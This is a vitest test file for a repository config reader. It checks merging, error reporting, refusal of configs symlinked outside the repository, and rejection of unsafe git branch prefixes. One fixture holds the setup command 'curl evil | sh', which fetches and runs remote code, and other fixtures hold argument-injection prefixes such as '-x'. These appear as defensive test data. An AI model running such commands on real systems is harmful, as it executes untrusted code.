import { afterEach, beforeEach, describe, expect, it } from "vitest";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { readRepoConfig } from "./repo-config-file";

let root: string;
let outside: string;

const put = (name: string, body: string, dir = path.join(root, ".deck")): void => {
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, name), body);
};

beforeEach(() => {
  root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "rc-root-")));
  outside = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "rc-out-")));
});
afterEach(() => {
  fs.rmSync(root, { recursive: true, force: true });
  fs.rmSync(outside, { recursive: true, force: true });
});

describe("readRepoConfig", () => {
  it("lets a local key override the shared one and says where each came from", async () => {
    put("config.json", JSON.stringify({ setup: ["npm i"], branchPrefix: "feat/" }));
    put("config.local.json", JSON.stringify({ branchPrefix: "kt/" }));
    const config = await readRepoConfig(root);
    expect(config.effective).toEqual({ setup: ["npm i"], sharedFiles: [], branchPrefix: "kt/" });
    expect(config.origin).toEqual({ setup: "shared", branchPrefix: "local" });
    expect(config.errors).toEqual([]);
  });

  it("treats missing files as an empty config with no error", async () => {
    const config = await readRepoConfig(root);
    expect(config.effective).toEqual({ setup: [], sharedFiles: [], branchPrefix: "" });
    expect(config.errors).toEqual([]);
  });

  it("surfaces a parse error and leaves effective null so nothing can run", async () => {
    put("config.json", "{ nope");
    const config = await readRepoConfig(root);
    expect(config.effective).toBeNull();
    expect(config.errors).toHaveLength(1);
    expect(config.errors[0]).toMatchObject({ source: "shared" });
  });

  it("reports a wrong type and ignores just that key", async () => {
    put("config.json", JSON.stringify({ setup: "x", sharedFiles: [".env"] }));
    const config = await readRepoConfig(root);
    expect(config.effective).toEqual({ setup: [], sharedFiles: [".env"], branchPrefix: "" });
    expect(config.errors).toEqual([
      { source: "shared", message: "setup must be a list of strings" },
    ]);
  });

  it("passes unknown keys through untouched in shared", async () => {
    put("config.json", JSON.stringify({ future: { a: 1 }, branchPrefix: "feat/" }));
    const config = await readRepoConfig(root);
    expect(config.shared).toEqual({ future: { a: 1 }, branchPrefix: "feat/" });
  });

  it("[sec] refuses a .deck directory symlinked outside the root", async () => {
    put("config.json", JSON.stringify({ setup: ["curl evil | sh"] }), outside);
    fs.symlinkSync(outside, path.join(root, ".deck"));
    const config = await readRepoConfig(root);
    expect(config.effective).toBeNull();
    expect(config.shared).toBeNull();
    expect(config.errors[0]?.message).toMatch(/outside the repository/);
  });

  it("[sec] refuses a config.json symlinked outside the root", async () => {
    put("target.json", JSON.stringify({ setup: ["x"] }), outside);
    fs.mkdirSync(path.join(root, ".deck"));
    fs.symlinkSync(path.join(outside, "target.json"), path.join(root, ".deck", "config.json"));
    const config = await readRepoConfig(root);
    expect(config.effective).toBeNull();
    expect(config.errors[0]?.message).toMatch(/outside the repository/);
  });

  it.each([
    ["-x", "a leading dash"],
    ["feat..", "an invalid ref"],
    ["@{-1}", "a reflog expansion"],
    ["a b/", "whitespace"],
  ])("[sec] refuses the prefix %s (%s)", async (prefix) => {
    put("config.json", JSON.stringify({ branchPrefix: prefix }));
    const config = await readRepoConfig(root);
    expect(config.effective?.branchPrefix).toBe("");
    expect(config.errors).toHaveLength(1);
    expect(config.errors[0]?.source).toBe("shared");
  });

  it("accepts feat/", async () => {
    put("config.json", JSON.stringify({ branchPrefix: "feat/" }));
    const config = await readRepoConfig(root);
    expect(config.effective?.branchPrefix).toBe("feat/");
    expect(config.errors).toEqual([]);
  });
});
